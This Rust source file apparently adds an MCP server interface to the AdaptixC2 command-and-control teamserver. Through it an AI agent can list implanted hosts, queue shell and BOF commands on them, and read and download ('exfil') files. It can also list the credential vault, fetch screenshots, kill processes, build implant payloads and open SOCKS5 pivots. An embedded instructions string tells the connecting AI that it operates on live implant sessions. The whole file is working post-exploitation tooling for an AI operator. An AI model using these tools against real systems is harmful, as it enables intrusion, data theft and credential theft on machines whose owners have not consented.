use crate::auth::{AuthUser, ConnectorContext};
use adaptix_core::Teamserver;
use adaptix_protocol::{
    McpRequest, McpResponse, McpTextContent, McpTool, TUNNEL_TYPE_SOCKS5,
    TUNNEL_TYPE_SOCKS5_AUTH, MCP_PROTOCOL_VERSION,
};
use axum::extract::State;
use axum::http::StatusCode;
use axum::response::{IntoResponse, Response};
use axum::Json;
use base64::engine::general_purpose::STANDARD;
use base64::Engine;
use serde_json::{json, Value};
use std::sync::Arc;

pub async fn mcp_get_or_delete() -> StatusCode {
    StatusCode::METHOD_NOT_ALLOWED
}

pub async fn mcp_post(
    State(ctx): State<Arc<ConnectorContext>>,
    auth: AuthUser,
    body: axum::body::Bytes,
) -> Response {
    let ts = Arc::clone(&ctx.ts);
    let req: McpRequest = match serde_json::from_slice(&body) {
        Ok(r) => r,
        Err(e) => {
            return (
                StatusCode::OK,
                Json(McpResponse::err(None, -32700, format!("parse error: {}", e))),
            )
                .into_response()
        }
    };

    if req.id.is_none() {
        return StatusCode::ACCEPTED.into_response();
    }

    let resp = match req.method.as_str() {
        "initialize" => {
            let negotiated = negotiate_version(req.params.as_ref());
            McpResponse::ok(
                req.id,
                json!({
                    "protocolVersion": negotiated,
                    "capabilities": { "tools": { "listChanged": false } },
                    "serverInfo": { "name": "adaptixc2", "version": "2.0" },
                    "instructions": "AdaptixC2 teamserver. Tools operate on live implant sessions: list hosts with list_agents, run shell/BOF commands per host with agent_command, poll results with agent_tasks. Commands are queued and picked up on each host's next check-in (sleep), so results may take seconds to minutes.",
                }),
            )
        }
        "ping" => McpResponse::ok(req.id, json!({})),
        "tools/list" => McpResponse::ok(req.id, json!({ "tools": all_mcp_tools() })),
        "tools/call" => {
            let name = req
                .params
                .as_ref()
                .and_then(|p| p.get("name"))
                .and_then(|v| v.as_str())
                .unwrap_or("")
                .to_string();
            let args = req
                .params
                .as_ref()
                .and_then(|p| p.get("arguments"))
                .cloned()
                .unwrap_or(Value::Object(Default::default()));
            let user = if auth.username.is_empty() {
                "mcp".to_string()
            } else {
                auth.username
            };
            if name.is_empty() {
                McpResponse::err(req.id, -32602, "missing tool name")
            } else {
                let (text, is_err) = call_tool(&ts, &name, &args, &user).await;
                let mut res = json!({
                    "content": [McpTextContent { content_type: "text", text }],
                });
                if is_err {
                    res.as_object_mut()
                        .unwrap()
                        .insert("isError".into(), Value::Bool(true));
                }
                McpResponse::ok(req.id, res)
            }
        }
        other => McpResponse::err(req.id, -32601, format!("method not found: {}", other)),
    };

    (StatusCode::OK, Json(resp)).into_response()
}

fn negotiate_version(params: Option<&Value>) -> &'static str {
    let client = params
        .and_then(|p| p.get("protocolVersion"))
        .and_then(|v| v.as_str())
        .unwrap_or("");
    match client {
        "2024-11-05" => "2024-11-05",
        "2025-03-26" => "2025-03-26",
        "2025-06-18" => "2025-06-18",
        _ => MCP_PROTOCOL_VERSION,
    }
}

fn schema(props: Value, required: &[&str]) -> Value {
    json!({
        "type": "object",
        "properties": props,
        "required": required,
    })
}

pub fn all_mcp_tools() -> Vec<McpTool> {
    vec![
        McpTool {
            name: "server_status".into(),
            title: Some("C2 overview".into()),
            description: "Teamserver overview: agent (host) counts, online counts and listener counts. Start here.".into(),
            input_schema: schema(json!({}), &[]),
        },
        McpTool {
            name: "list_agents".into(),
            title: Some("List implant hosts".into()),
            description: "All implant sessions (hosts): id, computer, user, IPs, OS, listener, tags, last check-in. a_os: 0=unknown 1=Windows 2=Linux 3=macOS.".into(),
            input_schema: schema(json!({}), &[]),
        },
        McpTool {
            name: "get_agent".into(),
            title: Some("Get one host".into()),
            description: "One implant session by id (8-32 hex).".into(),
            input_schema: schema(json!({"agent_id":{"type":"string","description":"Agent/session id (hex)"}}), &["agent_id"]),
        },
        McpTool {
            name: "agent_command".into(),
            title: Some("Run command on host".into()),
            description: "Queue a console command on a host (same parser as web console 'raw' endpoint). Output is async - poll agent_tasks.".into(),
            input_schema: schema(
                json!({
                    "agent_id":{"type":"string","description":"Target host id"},
                    "cmdline":{"type":"string","description":"Command line"}
                }),
                &["agent_id", "cmdline"],
            ),
        },
        McpTool {
            name: "agent_tasks".into(),
            title: Some("Poll task results".into()),
            description: "Completed task records for a host (command output lives in a_text).".into(),
            input_schema: schema(
                json!({
                    "agent_id":{"type":"string","description":"Host id"},
                    "limit":{"type":"integer","description":"Max records (default 20)"}
                }),
                &["agent_id"],
            ),
        },
        McpTool {
            name: "list_listeners".into(),
            title: Some("List listeners".into()),
            description: "All listeners: name, type, protocol, bind host/port, status.".into(),
            input_schema: schema(json!({}), &[]),
        },
        McpTool {
            name: "listener_create".into(),
            title: Some("Create listener".into()),
            description: "Create + start a listener.".into(),
            input_schema: schema(
                json!({
                    "name":{"type":"string","description":"Listener name"},
                    "config_type":{"type":"string","description":"Registered type"},
                    "config":{"type":"string","description":"Listener config JSON string"}
                }),
                &["name", "config_type", "config"],
            ),
        },
        McpTool {
            name: "listener_stop".into(),
            title: Some("Stop listener".into()),
            description: "Stop a running listener by name.".into(),
            input_schema: schema(
                json!({
                    "name":{"type":"string","description":"Listener name"},
                    "config_type":{"type":"string","description":"Registered type"}
                }),
                &["name", "config_type"],
            ),
        },
        McpTool {
            name: "generate_payload".into(),
            title: Some("Generate implant payload".into()),
            description: "Generate an implant build (agent + listener + config). Returns filename and base64 content.".into(),
            input_schema: schema(
                json!({
                    "agent":{"type":"string","description":"Agent name"},
                    "config":{"type":"string","description":"Build config JSON string"},
                    "listener_name":{"type":"array","items":{"type":"string"},"minItems":1}
                }),
                &["agent", "config", "listener_name"],
            ),
        },
        McpTool {
            name: "credentials_list".into(),
            title: Some("List credentials".into()),
            description: "Team credential vault.".into(),
            input_schema: schema(json!({}), &[]),
        },
        McpTool {
            name: "targets_list".into(),
            title: Some("List targets".into()),
            description: "Target asset registry.".into(),
            input_schema: schema(json!({}), &[]),
        },
        McpTool {
            name: "chat_send".into(),
            title: Some("Team chat".into()),
            description: "Send a message to the operator team chat.".into(),
            input_schema: schema(json!({"message":{"type":"string","description":"Message text"}}), &["message"]),
        },
        McpTool {
            name: "file_list".into(),
            title: Some("List directory on host".into()),
            description: "List a directory on a host (queued like console `ls`).".into(),
            input_schema: schema(
                json!({"agent_id":{"type":"string","description":"Host id"},"path":{"type":"string","description":"Directory path"}}),
                &["agent_id"],
            ),
        },
        McpTool {
            name: "file_read".into(),
            title: Some("Read file on host".into()),
            description: "Read a file's content on a host (console `cat`).".into(),
            input_schema: schema(
                json!({"agent_id":{"type":"string","description":"Host id"},"path":{"type":"string","description":"File path"}}),
                &["agent_id", "path"],
            ),
        },
        McpTool {
            name: "file_download".into(),
            title: Some("Download file from host".into()),
            description: "Queue a console `download` for a file.".into(),
            input_schema: schema(
                json!({"agent_id":{"type":"string","description":"Host id"},"path":{"type":"string","description":"File path"}}),
                &["agent_id", "path"],
            ),
        },
        McpTool {
            name: "process_list".into(),
            title: Some("List processes on host".into()),
            description: "Queue a process listing.".into(),
            input_schema: schema(json!({"agent_id":{"type":"string","description":"Host id"}}), &["agent_id"]),
        },
        McpTool {
            name: "process_kill".into(),
            title: Some("Kill process on host".into()),
            description: "Kill a process by PID.".into(),
            input_schema: schema(
                json!({"agent_id":{"type":"string","description":"Host id"},"pid":{"type":"integer","description":"Process id"}}),
                &["agent_id", "pid"],
            ),
        },
        McpTool {
            name: "bof_execute".into(),
            title: Some("Execute BOF on host".into()),
            description: "Run a BOF object on a host (execute bof <path> [args]).".into(),
            input_schema: schema(
                json!({
                    "agent_id":{"type":"string","description":"Host id"},
                    "bof_path":{"type":"string","description":"Server-side .o path"},
                    "args":{"type":"string","description":"Argument string"}
                }),
                &["agent_id", "bof_path"],
            ),
        },
        McpTool {
            name: "bofs_hint".into(),
            title: Some("Where BOFs live".into()),
            description: "Hints for locating BOF objects.".into(),
            input_schema: schema(json!({}), &[]),
        },
        McpTool {
            name: "command_tree".into(),
            title: Some("Full command tree".into()),
            description: "Every command registered per agent/listener/OS.".into(),
            input_schema: schema(json!({}), &[]),
        },
        McpTool {
            name: "build_schema".into(),
            title: Some("Payload build form".into()),
            description: "Declared build-parameter form for an agent+listener type.".into(),
            input_schema: schema(
                json!({"agent":{"type":"string"},"listener_type":{"type":"string"}}),
                &["agent", "listener_type"],
            ),
        },
        McpTool {
            name: "downloads_list".into(),
            title: Some("List exfil downloads".into()),
            description: "Files queued via file_download / console download.".into(),
            input_schema: schema(json!({}), &[]),
        },
        McpTool {
            name: "download_get".into(),
            title: Some("Fetch downloaded file".into()),
            description: "Fetch a completed download's bytes by file id (base64).".into(),
            input_schema: schema(json!({"file_id":{"type":"string"}}), &["file_id"]),
        },
        McpTool {
            name: "screenshots_list".into(),
            title: Some("List screenshots".into()),
            description: "Screenshots captured from hosts.".into(),
            input_schema: schema(json!({}), &[]),
        },
        McpTool {
            name: "screenshot_get".into(),
            title: Some("Fetch screenshot".into()),
            description: "Fetch a screenshot PNG by id (base64).".into(),
            input_schema: schema(json!({"screen_id":{"type":"string"}}), &["screen_id"]),
        },
        McpTool {
            name: "agent_set_tag".into(),
            title: Some("Tag a host".into()),
            description: "Set tag/label of a host.".into(),
            input_schema: schema(json!({"agent_id":{"type":"string"},"tag":{"type":"string"}}), &["agent_id", "tag"]),
        },
        McpTool {
            name: "agent_remove".into(),
            title: Some("Remove host record".into()),
            description: "Delete a host session from the teamserver.".into(),
            input_schema: schema(json!({"agent_id":{"type":"string"}}), &["agent_id"]),
        },
        McpTool {
            name: "tunnels_list".into(),
            title: Some("List tunnels".into()),
            description: "SOCKS proxies and port forwards.".into(),
            input_schema: schema(json!({}), &[]),
        },
        McpTool {
            name: "tunnel_create_socks5".into(),
            title: Some("Open SOCKS5 proxy".into()),
            description: "Create a SOCKS5 proxy on the teamserver routed through a host.".into(),
            input_schema: schema(
                json!({
                    "agent_id":{"type":"string"},
                    "listen_host":{"type":"string"},
                    "listen_port":{"type":"integer"},
                    "username":{"type":"string"},
                    "password":{"type":"string"}
                }),
                &["agent_id", "listen_port"],
            ),
        },
    ]
}

async fn call_tool(ts: &Arc<Teamserver>, name: &str, args: &Value, username: &str) -> (String, bool) {
    let s = |k: &str| args.get(k).and_then(|v| v.as_str()).unwrap_or("").to_string();
    match name {
        "server_status" => {
            let agents = ts.agent_list();
            let listeners = ts.listener_list();
            let active = agents
                .iter()
                .filter(|a| a.mark.is_empty() || a.mark == "Active")
                .count();
            let listening = listeners.iter().filter(|l| l.status == "Listen").count();
            let out = json!({
                "agents_total": agents.len(),
                "agents_active": active,
                "listeners_total": listeners.len(),
                "listeners_listening": listening,
            });
            (serde_json::to_string_pretty(&out).unwrap_or_default(), false)
        }
        "list_agents" => (
            serde_json::to_string(&ts.agent_list()).unwrap_or_else(|_| "[]".into()),
            false,
        ),
        "get_agent" => {
            let id = s("agent_id");
            if id.is_empty() {
                return ("agent_id is required".into(), true);
            }
            let filtered: Vec<_> = ts
                .agent_list()
                .into_iter()
                .filter(|a| a.id == id)
                .collect();
            (serde_json::to_string(&filtered).unwrap_or_else(|_| "[]".into()), false)
        }
        "agent_command" => queue_cmd(ts, &s("agent_id"), username, &s("cmdline"), "").await,
        "agent_tasks" => {
            let id = s("agent_id");
            if id.is_empty() {
                return ("agent_id is required".into(), true);
            }
            let limit = args.get("limit").and_then(|v| v.as_i64()).unwrap_or(20).clamp(1, 200);
            match ts.task_list_completed(&id, limit, 0) {
                Ok(tasks) => (serde_json::to_string(&tasks).unwrap_or_else(|_| "[]".into()), false),
                Err(e) => (e, true),
            }
        }
        "list_listeners" => (
            serde_json::to_string(&ts.listener_list()).unwrap_or_else(|_| "[]".into()),
            false,
        ),
        "listener_create" => {
            let lname = s("name");
            let ctype = s("config_type");
            let cfg = s("config");
            match ts.listener_start(&lname, &ctype, &cfg, 0, "", Vec::new(), false).await {
                Ok(()) => (format!("listener '{}' ({}) started", lname, ctype), false),
                Err(e) => (e, true),
            }
        }
        "listener_stop" => {
            let lname = s("name");
            match ts.listener_stop(&lname).await {
                Ok(()) => (format!("listener '{}' stopped", lname), false),
                Err(e) => (e, true),
            }
        }
        "generate_payload" => {
            let agent = s("agent");
            let config = s("config");
            let listeners: Vec<String> = args
                .get("listener_name")
                .and_then(|v| serde_json::from_value(v.clone()).ok())
                .unwrap_or_default();
            if agent.is_empty() || listeners.is_empty() {
                return ("agent and listener_name are required".into(), true);
            }
            match ts.agent_build_sync_once(&agent, &config, &listeners).await {
                Ok((bytes, filename)) => (
                    json!({
                        "filename": filename,
                        "size": bytes.len(),
                        "base64": STANDARD.encode(bytes),
                    })
                    .to_string(),
                    false,
                ),
                Err(e) => (e, true),
            }
        }
        "credentials_list" => match ts.creds_list_json() {
            Ok(j) => (j, false),
            Err(e) => (e, true),
        },
        "targets_list" => match ts.targets_list_json() {
            Ok(j) => (j, false),
            Err(e) => (e, true),
        },
        "chat_send" => {
            let msg = s("message");
            if msg.is_empty() {
                return ("message is required".into(), true);
            }
            ts.chat_send(username, &msg);
            ("sent".into(), false)
        }
        "file_list" => {
            let p = s("path");
            let cmd = format!("ls {}", quote_arg(if p.is_empty() { "." } else { &p }));
            queue_cmd(ts, &s("agent_id"), username, &cmd, "").await
        }
        "file_read" => {
            let p = s("path");
            if p.is_empty() {
                return ("path is required".into(), true);
            }
            queue_cmd(ts, &s("agent_id"), username, &format!("cat {}", quote_arg(&p)), "").await
        }
        "file_download" => {
            let p = s("path");
            if p.is_empty() {
                return ("path is required".into(), true);
            }
            queue_cmd(
                ts,
                &s("agent_id"),
                username,
                &format!("download {}", quote_arg(&p)),
                " - fetch bytes later with download_get",
            )
            .await
        }
        "process_list" => {
            let id = s("agent_id");
            let is_win = ts.agent_context(&id).map(|c| c.os == 1).unwrap_or(false);
            let cmd = if is_win { "ps list" } else { "ps" };
            queue_cmd(ts, &id, username, cmd, "").await
        }
        "process_kill" => {
            let id = s("agent_id");
            let pid = args.get("pid").and_then(|v| v.as_i64()).unwrap_or(0);
            if pid == 0 {
                return ("pid is required".into(), true);
            }
            let is_win = ts.agent_context(&id).map(|c| c.os == 1).unwrap_or(false);
            let cmd = if is_win {
                format!("ps kill {}", pid)
            } else {
                format!("kill {}", pid)
            };
            queue_cmd(ts, &id, username, &cmd, "").await
        }
        "bof_execute" => {
            let id = s("agent_id");
            let bof_path = s("bof_path");
            if id.is_empty() || bof_path.is_empty() {
                return ("agent_id and bof_path are required".into(), true);
            }
            let mut cmd = format!("execute bof {}", quote_arg(&bof_path));
            let extra = s("args");
            if !extra.trim().is_empty() {
                cmd.push(' ');
                cmd.push_str(extra.trim());
            }
            queue_cmd(ts, &id, username, &cmd, "").await
        }
        "bofs_hint" => (
            serde_json::to_string_pretty(&json!({
                "extension_kit": "Extension-Kit/<Suite>/_bin/<name>.<arch>.o on the teamserver",
                "linux_agent": "linux agent BOFs via /api/bofs/* routes served by linux_agent plugin",
                "arch_note": ".x64.o for 64-bit hosts; some suites ship .x86.o",
            }))
            .unwrap_or_default(),
            false,
        ),
        "command_tree" => match ts.axscript_commands() {
            Ok(j) => (j, false),
            Err(e) => (e, true),
        },
        "build_schema" => match ts.agent_build_schema(&s("agent"), &s("listener_type")) {
            Ok(j) => (j, false),
            Err(e) => (e, true),
        },
        "downloads_list" => match ts.download_list_json() {
            Ok(j) => (j, false),
            Err(e) => (e, true),
        },
        "download_get" => match ts.download_sync(&s("file_id")) {
            Ok((_, bytes)) => (
                json!({ "base64": STANDARD.encode(bytes) }).to_string(),
                false,
            ),
            Err(e) => (e, true),
        },
        "screenshots_list" => match ts.screenshot_list_json() {
            Ok(j) => (j, false),
            Err(e) => (e, true),
        },
        "screenshot_get" => match ts.screenshot_get_image(&s("screen_id")) {
            Ok(bytes) => (
                json!({ "mime": "image/png", "base64": STANDARD.encode(bytes) }).to_string(),
                false,
            ),
            Err(e) => (e, true),
        },
        "agent_set_tag" => match ts.agent_set_tag(&[s("agent_id")], &s("tag")) {
            Ok(()) => ("tag updated".into(), false),
            Err(e) => (e, true),
        },
        "agent_remove" => {
            let id = s("agent_id");
            match ts.agent_remove(&id) {
                Ok(()) => (format!("removed {}", id), false),
                Err(e) => (e, true),
            }
        }
        "tunnels_list" => match ts.tunnel_list_json() {
            Ok(j) => (j, false),
            Err(e) => (e, true),
        },
        "tunnel_create_socks5" => {
            let id = s("agent_id");
            let mut lhost = s("listen_host");
            if lhost.is_empty() {
                lhost = "127.0.0.1".into();
            }
            let lport = args.get("listen_port").and_then(|v| v.as_i64()).unwrap_or(0) as i32;
            if id.is_empty() || lport == 0 {
                return ("agent_id and listen_port are required".into(), true);
            }
            let user = s("username");
            let pass = s("password");
            let ttype = if user.is_empty() {
                TUNNEL_TYPE_SOCKS5
            } else {
                TUNNEL_TYPE_SOCKS5_AUTH
            };
            match ts
                .tunnel_client_start(
                    &id,
                    true,
                    ttype,
                    &format!("socks5 via {}", id),
                    &lhost,
                    lport,
                    username,
                    "",
                    0,
                    &user,
                    &pass,
                )
                .await
            {
                Ok(tid) => (tid, false),
                Err(e) => (e, true),
            }
        }
        other => (format!("unknown tool: {}", other), true),
    }
}

async fn queue_cmd(
    ts: &Arc<Teamserver>,
    agent_id: &str,
    username: &str,
    cmdline: &str,
    note: &str,
) -> (String, bool) {
    if agent_id.is_empty() || cmdline.is_empty() {
        return ("agent_id and cmdline are required".into(), true);
    }
    if !ts.agents.contains_key(agent_id) {
        return (format!("agent '{}' not found", agent_id), true);
    }
    match ts.axscript_parse_and_execute(agent_id, username, cmdline).await {
        Ok(()) => (
            format!("queued `{}` on {} (poll agent_tasks){}", cmdline, agent_id, note),
            false,
        ),
        Err(e) => (e, true),
    }
}

fn quote_arg(s: &str) -> String {
    if s.contains([' ', '"', '\t']) {
        format!("\"{}\"", s.replace('\\', "\\\\").replace('"', "\\\""))
    } else {
        s.to_string()
    }
}
